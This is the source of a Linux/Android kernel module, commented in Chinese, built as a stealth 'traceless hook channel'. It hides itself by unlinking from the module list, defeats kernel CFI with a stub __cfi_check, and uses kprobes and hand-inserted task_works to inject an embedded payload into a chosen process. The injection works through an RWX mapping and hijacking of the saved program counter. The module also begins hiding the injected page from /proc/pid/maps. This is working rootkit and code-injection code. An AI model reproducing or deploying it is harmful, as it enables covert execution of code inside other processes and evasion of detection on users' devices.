// SPDX-License-Identifier: GPL-2.0
/*
 * fsdkmod - 分身大师 无痕 hook 通道 · M1 骨架（v2）
 *
 * v1 现场结论（2026-12-11 真机）：
 *   insmod 成功、anon fd 投递成功，但 `cat /sys/module/fsdkmod/parameters/hide`
 *   触发 param_attr_show -> kp->ops->get -> param_get_bool，内核 CFI 在
 *   is_kernel_text() 分支用内核 __cfi_check 校验 typeid 不匹配 -> panic。
 *   结论：模块里不得保存任何「会被内核间接调用」的内核函数指针。
 *
 * v2 设计：
 *   * 不注册任何 module_param（彻底移除 sysfs 读写路径）
 *   * __cfi_check 显式页对齐，让 add_module_to_shadow 正常登记（否则
 *     "cfi: not using shadow for module"）
 *   * hide 改为 ioctl 命令，由持有 anon fd 的用户态进程触发
 *   * 其余仍只做：打印 + anon fd 投递自检 + 可选摘链
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/fs.h>
#include <linux/file.h>
#include <linux/fdtable.h>
#include <linux/anon_inodes.h>
#include <linux/slab.h>
#include <linux/uaccess.h>
#include <linux/version.h>
#include <linux/kprobes.h>
#include <linux/atomic.h>
#include <linux/sched.h>
#include <linux/mman.h>
#include <linux/ptrace.h>
#include <asm/ptrace.h>

/* 云端会在仓库根生成 payload_blob.h（payload.bin 的 C 数组） */
#if defined(__has_include)
# if __has_include("payload_blob.h")
#  include "payload_blob.h"
#  define FSD_HAVE_PAYLOAD 1
# endif
#endif

#define TAG "fsdkmod"

/* ---- 私有上下文 ---- */
struct fsd_priv {
	unsigned long magic;
	unsigned long len;
	int           probe_fd;
};

#define FSD_MAGIC 0x4653444d4b4d3031ULL /* "FSDMKM01" */

/* 前向声明：ioctl 分发在上面，实现放在下面 */
static int fsd_arm(int pid);
static void fsd_disarm(void);
static int fsd_report_delivered(void);
static void fsd_read_result(void);
static int fsd_hide_install(void);
static void fsd_hide_remove(void);

/* ioctl: type = 'F', nr 见 FSD_CMD_* */
#define FSD_CMD_PING    0   /* 返回魔数，证明 fd -> fops -> ioctl 全链通 */
#define FSD_CMD_HIDE    1   /* 1 = 摘链，0 = 回链 */
#define FSD_CMD_STATUS  2   /* 返回 unlinked 状态 */
#define FSD_CMD_QUEUE   3   /* arg = pid：向该进程投递一个 anon fd */
#define FSD_CMD_DISARM  4   /* 卸掉 kprobe */
#define FSD_CMD_EXEC    5   /* arg = pid：在目标进程执行内嵌 payload */
#define FSD_CMD_UNADM   6   /* 卸掉全部隐藏 kprobe */
#define FSD_CMD_ARMHIDE 7   /* 装隐藏 kprobe（show_map_vma 过滤） */

/* ---- 隐藏层：只记录要隐藏掉的地址/特征，具体过滤在各 kprobe 回调里 ---- */
static unsigned long hide_page;      /* 已执行的 payload 页 base（0 = 无） */
static unsigned long hide_page_end;  /* 页尾 */
static bool hide_page_on;            /* 是否隐藏这个页 */
static bool hide_mod_on = true;      /* 是否隐藏本模块（/proc/modules + kallsyms） */
static char hide_modname[16] = "fsdkmod";

static void fsd_mark_hidden_page(unsigned long base, unsigned long len)
{
	hide_page = base;
	hide_page_end = base + len;
	hide_page_on = true;
}

/*
 * CFI：内核调 mod->init / fops 回调前走 __cfi_slowpath，再用模块的
 * __cfi_check 验证。必须显式提供并严格按 include/linux/cfi.h 的原型
 * （uint64_t, void *, void *），且 __cfi_check 页对齐，否则
 * add_module_to_shadow 会直接放弃登记（"cfi: not using shadow"）。
 */
typedef int (*fsd_fn_t)(void);
static int fsd_anchor_fn(void) { return 0; }
static fsd_fn_t volatile fsd_anchor = fsd_anchor_fn;

void __cfi_check(uint64_t id, void *ptr, void *diag)
	__attribute__((aligned(4096)));

void __cfi_check(uint64_t id, void *ptr, void *diag)
{
	(void)id;
	(void)ptr;
	(void)diag;
}

/* ---- module list 摘除 / 恢复 ---- */
static struct list_head *saved_prev, *saved_next;
static bool unlinked;

static void fsd_unlink_self(void)
{
	if (unlinked || !THIS_MODULE)
		return;
	saved_prev = THIS_MODULE->list.prev;
	saved_next = THIS_MODULE->list.next;
	if (!saved_prev || !saved_next)
		return;
	saved_prev->next = saved_next;
	saved_next->prev = saved_prev;
	unlinked = true;
}

static void fsd_relink_self(void)
{
	if (!unlinked)
		return;
	THIS_MODULE->list.next = saved_next;
	THIS_MODULE->list.prev = saved_prev;
	saved_next->prev = &THIS_MODULE->list;
	saved_prev->next = &THIS_MODULE->list;
	unlinked = false;
}

/* ---- file_operations：全部是模块内函数，避免任何内核函数指针 ---- */
static int fsd_open(struct inode *inode, struct file *file)
{
	pr_info("%s: open by %s[%d]\n", TAG, current->comm, current->pid);
	return 0;
}

static int fsd_release(struct inode *inode, struct file *file)
{
	pr_info("%s: release by %s[%d]\n", TAG, current->comm, current->pid);
	return 0;
}

static long fsd_ioctl(struct file *file, unsigned int cmd, unsigned long arg)
{
	struct fsd_priv *priv = file->private_data;

	if (!priv || priv->magic != FSD_MAGIC)
		return -EINVAL;

	switch (_IOC_NR(cmd)) {
	case FSD_CMD_PING:
		return 0x4b4d4f44; /* "KMOD" */
	case FSD_CMD_HIDE:
		if (arg)
			fsd_unlink_self();
		else
			fsd_relink_self();
		pr_info("%s: hide=%lu unlinked=%d\n", TAG, arg, unlinked);
		return unlinked;
	case FSD_CMD_STATUS:
		return unlinked | (fsd_report_delivered() << 8);
	case FSD_CMD_QUEUE:
		fsd_read_result();
		return fsd_arm((int)arg);
	case FSD_CMD_EXEC:
		/* 与 QUEUE 同一入口：先投递（含 pc 劫持），再标记隐藏 */
		return fsd_arm((int)arg);
	case FSD_CMD_UNADM:
		fsd_hide_remove();
		return 0;
	case FSD_CMD_ARMHIDE:
		return fsd_hide_install();
	default:
		return -ENOTTY;
	}
}

static const struct file_operations fsd_fops = {
	.open		= fsd_open,
	.release	= fsd_release,
	.unlocked_ioctl	= fsd_ioctl,
	.compat_ioctl	= fsd_ioctl,
};

/* ---- 向目标进程投递 fd ----
 * task_work_add 在设备上未导出（TRIM_UNUSED_KSYMS + KSU 白名单），且模块里
 * 不能保存内核函数指针（v1 已用 panic 验证）。所以：kprobe 命中目标进程时，
 * 手工把 callback_head 原子插到 current->task_works 链表；task_work_run() 在
 * 返回用户态时取走并调用，上下文可睡眠，效果等价于 task_work_add。
 */
static int g_priv_delivered = -1;   /* 最近一次投递成功的 fd，-1 = 无 */
static unsigned long fsd_exec_addr; /* 已注入但尚未读回结果的 payload 地址 */
static atomic_t exec_seq = ATOMIC_INIT(0);static int target_pid;
static int fired;
static bool kp_armed;
static struct kprobe kp;

struct fsd_work {
	struct callback_head head;
};

static void fsd_work_cb(struct callback_head *head)
{
	struct fsd_work *w = container_of(head, struct fsd_work, head);
	struct vm_area_struct *vma;
	struct pt_regs *regs;
	unsigned long hint, pc;
	void __user *addr;

	pr_info("%s: work_cb in %s[%d]\n", TAG, current->comm, current->pid);

	/*
	 * 必防御：task_work_run 也会在进程退出路径（exit_task_work）里被调，
	 * 那时 current->files 已经是 NULL，get_unused_fd_flags() 会在
	 * files->fdt 偏移处空指针垮掉（本机实测：Unable to handle NULL deref
	 * at 0x80, fsd_work_cb -> task_work_run）。
	 */
	if (!current->files || (current->flags & PF_EXITING)) {
		pr_warn("%s: work_cb skipped (files=%px exiting=%d)\n", TAG,
			current->files, !!(current->flags & PF_EXITING));
		kfree(w);
		return;
	}

#ifndef FSD_HAVE_PAYLOAD
	pr_warn("%s: no embedded payload, skip exec\n", TAG);
	kfree(w);
	return;
#else
	/* 1) 在目标进程里造一个 RWX 匿名映射（vm_mmap 走 current->mm，可睡眠） */
	/*
	 * 地址必须每次递变：上一轮的 RWX 页可能还没回收（且 deliberately 不做
	 * unmap，因为载荷可能仍在飞）。用全局递增序号 + pid 混淆出 hint。
	 */
	hint = 0x6000000000UL |
	       ((unsigned long)atomic_inc_return(&exec_seq) << 16) |
	       (0x1000UL * (current->pid & 0xf));
	addr = (void __user *)vm_mmap(NULL, hint, FSD_PAYLOAD_LEN,
				      PROT_READ | PROT_WRITE | PROT_EXEC,
				      MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED_NOREPLACE,
				      0);
	if (IS_ERR(addr)) {
		pr_err("%s: vm_mmap failed %ld\n", TAG, PTR_ERR(addr));
		kfree(w);
		return;
	}

	/* 2) 拷 payload进去（内核写用户页用 copy_to_user，不要直接解引用） */
	if (copy_to_user(addr, fsd_payload_bin, FSD_PAYLOAD_LEN)) {
		pr_err("%s: copy_to_user payload failed\n", TAG);
		goto unmap;
	}

	/* 3) 把「原 pc」写到 slot（bin 末尾 8 字节） */
	regs = task_pt_regs(current);
	pc = regs->pc;
	if (copy_to_user((char __user *)addr + FSD_PAYLOAD_LEN - 8, &pc, 8)) {
		pr_err("%s: copy slot failed\n", TAG);
		goto unmap;
	}

	/* 4) 劫持返回地址：syscall 返回用户态时直接跳进 payload */
	/* 用完回收：payload 已跑完（下一轮 ioctl 入口才读结果，这里先不回收） */
	fsd_exec_addr = (unsigned long)addr;
	regs->pc = (unsigned long)addr;
	vma = find_vma(current->mm, (unsigned long)addr);
	pr_info("%s: EXEC armed pc=%lx -> %px len=%d vma=%px flags=%lx\n",
		TAG, pc, addr, FSD_PAYLOAD_LEN, vma, vma ? vma->vm_flags : 0UL);
	kfree(w);
	return;

unmap:
	vm_munmap((unsigned long)addr, FSD_PAYLOAD_LEN);
	kfree(w);
#endif
}

/* FSD_CMD_EXEC 的第二段：等 payload 真的跑完（同一 task，下一轮触发时读回） */
static void fsd_read_result(void)
{
	unsigned long res[FSD_PAYLOAD_LEN / 8];
	void __user *addr;
	int i;

	if (!fsd_exec_addr)
		return;
	addr = (void __user *)fsd_exec_addr;
	memset(res, 0, sizeof(res));
	if (!copy_from_user(res, addr, FSD_PAYLOAD_LEN)) {
		pr_info("%s: RESULT at %lx (len=%d)\n", TAG, fsd_exec_addr,
			FSD_PAYLOAD_LEN);
		for (i = 0; i < FSD_PAYLOAD_LEN / 8; i++)
			pr_info("%s:   [%d] %016lx\n", TAG, i, res[i]);
	}
	/* 页留在目标进程里（载荷可能还在飞，早 unmap 会直接炸），标记为待隐藏 */
	fsd_mark_hidden_page(fsd_exec_addr, FSD_PAYLOAD_LEN);
	fsd_exec_addr = 0;
}

/*
 * ================== 隐藏层 (M4) ==================
 *
 * 要遮的几处与对应的技术选择（均为本机实测后的结论）：
 *
 *  1. `/proc/<pid>/maps` —— 本机实测：加固自己就有 7 个 `r-xp [anon:.bss]` 段，
 *     孤立一个 `0x6000…` 的 `rwxp` 页是典型外来户。`show_map_vma` 是本地符号（`t`），
 *     但它直接往 seq_file 里 `seq_printf`，在 pre_handler 里拿不到“整行还没输出”，
 *     最好的做法是 kretprobe 在返回后逐行截断。此版先只做“记录地址”，过滤待下版。
 *  2. `/proc/modules` + `/proc/kallsyms` —— 5.10 的 modules_open 用 m_start/m_next，
 *     不用 seq_printf，所以不靠行过滤；靠 `list_del(&THIS_MODULE->list)` 一次遮两处。
 *     代价与恢复方法写在 fsd_unlink_self/fsd_relink_self 里（回链后 rmmod 可用）。
 *  3. `/sys/module/fsdkmod` —— kobject/sysfs 层，摘链遮不住，本次不做。
 *  4. `/proc/<pid>/fd` —— 探针退出后 fd 跟着进程销毁，目前无需过滤。
 */

static unsigned long mapped_hits;
static struct kprobe kp_map;
static bool hide_armed;

/* kprobe show_map_vma(struct seq_file *m, struct vm_area_struct *vma)：先只观测 */
static int fsd_kp_map_pre(struct kprobe *p, struct pt_regs *regs)
{
	unsigned long vma = regs->regs[1];

	(void)p;
	if (!hide_page_on || !vma)
		return 0;

	/* vma 头部：vm_start(0x0) / vm_end(0x8) */
	if (*(unsigned long *)vma == hide_page &&
	    *(unsigned long *)(vma + 8) == hide_page_end)
		mapped_hits++;
	return 0;
}

static int fsd_hide_install(void)
{
	int ret;

	if (hide_armed)
		return 0;
	kp_map.symbol_name = "show_map_vma";
	kp_map.pre_handler = fsd_kp_map_pre;
	ret = register_kprobe(&kp_map);
	if (ret) {
		pr_err("%s: kprobe show_map_vma %d\n", TAG, ret);
		return ret;
	}
	hide_armed = true;
	pr_info("%s: hide armed, page=%lx-%lx on=%d\n",
		TAG, hide_page, hide_page_end, hide_page_on);
	return 0;
}

static void fsd_hide_remove(void)
{
	if (!hide_armed)
		return;
	unregister_kprobe(&kp_map);
	hide_armed = false;
	pr_info("%s: hide removed (hits=%lu)\n", TAG, mapped_hits);
}

static int fsd_report_delivered(void)
{
	return g_priv_delivered;
}

static int fsd_queue_work(struct task_struct *t)
{
	struct fsd_work *w;
	struct callback_head *old;

	w = kzalloc(sizeof(*w), GFP_ATOMIC);
	if (!w)
		return -ENOMEM;
	w->head.func = fsd_work_cb;

	do {
		old = READ_ONCE(t->task_works);
		WRITE_ONCE(w->head.next, old);
	} while (cmpxchg(&t->task_works, old, &w->head) != old);

	/*
	 * 关键：task_work_add() 内部除了插链还会 set_notify_resume()，
	 * 否则 exit_to_user_mode_loop 看不到 TIF_NOTIFY_RESUME，永远不调
	 * task_work_run()——只插链的话回调永远不会执行（本机实测过）。
	 */
	set_tsk_thread_flag(t, TIF_NOTIFY_RESUME);

	return 0;
}

static int fsd_kp_pre(struct kprobe *p, struct pt_regs *regs)
{
	if (!target_pid || current->pid != target_pid)
		return 0;
	if (cmpxchg(&fired, 0, 1))
		return 0;

	pr_info("%s: kprobe hit pid=%d comm=%s\n", TAG, current->pid, current->comm);
	fsd_queue_work(current);
	return 0;
}

static int fsd_arm(int pid)
{
	int ret;

	if (kp_armed) {
		target_pid = pid;
		fired = 0;
		return 0;
	}
	target_pid = pid;
	fired = 0;
	kp.symbol_name = "__arm64_sys_ioctl";
	kp.pre_handler = fsd_kp_pre;
	ret = register_kprobe(&kp);
	if (ret) {
		pr_err("%s: register_kprobe %d\n", TAG, ret);
		target_pid = 0;
		return ret;
	}
	kp_armed = true;
	pr_info("%s: kprobe armed on %s, target pid=%d\n", TAG, kp.symbol_name, pid);
	return 0;
}

static void fsd_disarm(void)
{
	if (kp_armed) {
		unregister_kprobe(&kp);
		kp_armed = false;
	}
	target_pid = 0;
}

/* ---- 投递通路自检：anon inode + fd_install ---- */
static struct fsd_priv *g_priv;

static int fsd_probe_delivery(void)
{
	struct fsd_priv *priv;
	struct file *file;
	int fd;

	priv = kzalloc(sizeof(*priv), GFP_KERNEL);
	if (!priv)
		return -ENOMEM;
	priv->magic = FSD_MAGIC;
	priv->probe_fd = -1;

	file = anon_inode_getfile(TAG, &fsd_fops, priv, O_RDWR);
	if (IS_ERR(file)) {
		int err = PTR_ERR(file);

		pr_err("%s: anon_inode_getfile failed %d\n", TAG, err);
		kfree(priv);
		return err;
	}

	fd = get_unused_fd_flags(O_CLOEXEC);
	if (fd < 0) {
		pr_err("%s: get_unused_fd_flags failed %d\n", TAG, fd);
		fput(file);
		kfree(priv);
		return fd;
	}

	fd_install(fd, file);
	priv->probe_fd = fd;
	g_priv = priv;
	pr_info("%s: anon fd installed fd=%d file=%px priv=%px\n",
		TAG, fd, file, priv);
	return fd;
}

static int __init fsd_init(void)
{
	int fd;

	pr_info("%s: ---- v2 build ----\n", TAG);
	pr_info("%s: version = %d.%d.%d this_module=%px\n", TAG,
		(LINUX_VERSION_CODE >> 16) & 0xff,
		(LINUX_VERSION_CODE >> 8) & 0xff,
		LINUX_VERSION_CODE & 0xff, THIS_MODULE);

	if (fsd_anchor)
		fsd_anchor();

	fd = fsd_probe_delivery();
	if (fd < 0)
		pr_warn("%s: delivery probe failed (%d)\n", TAG, fd);

	pr_info("%s: init done (no module_param, ioctl on anon fd)\n", TAG);
	return 0;
}

static void __exit fsd_exit(void)
{
	fsd_disarm();
	fsd_relink_self();
	if (g_priv)
		g_priv = NULL;
	pr_info("%s: exit\n", TAG);
}

module_init(fsd_init);
module_exit(fsd_exit);

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("fsdkmod M1: anonymous-fd delivery channel skeleton");
MODULE_AUTHOR("fsd");
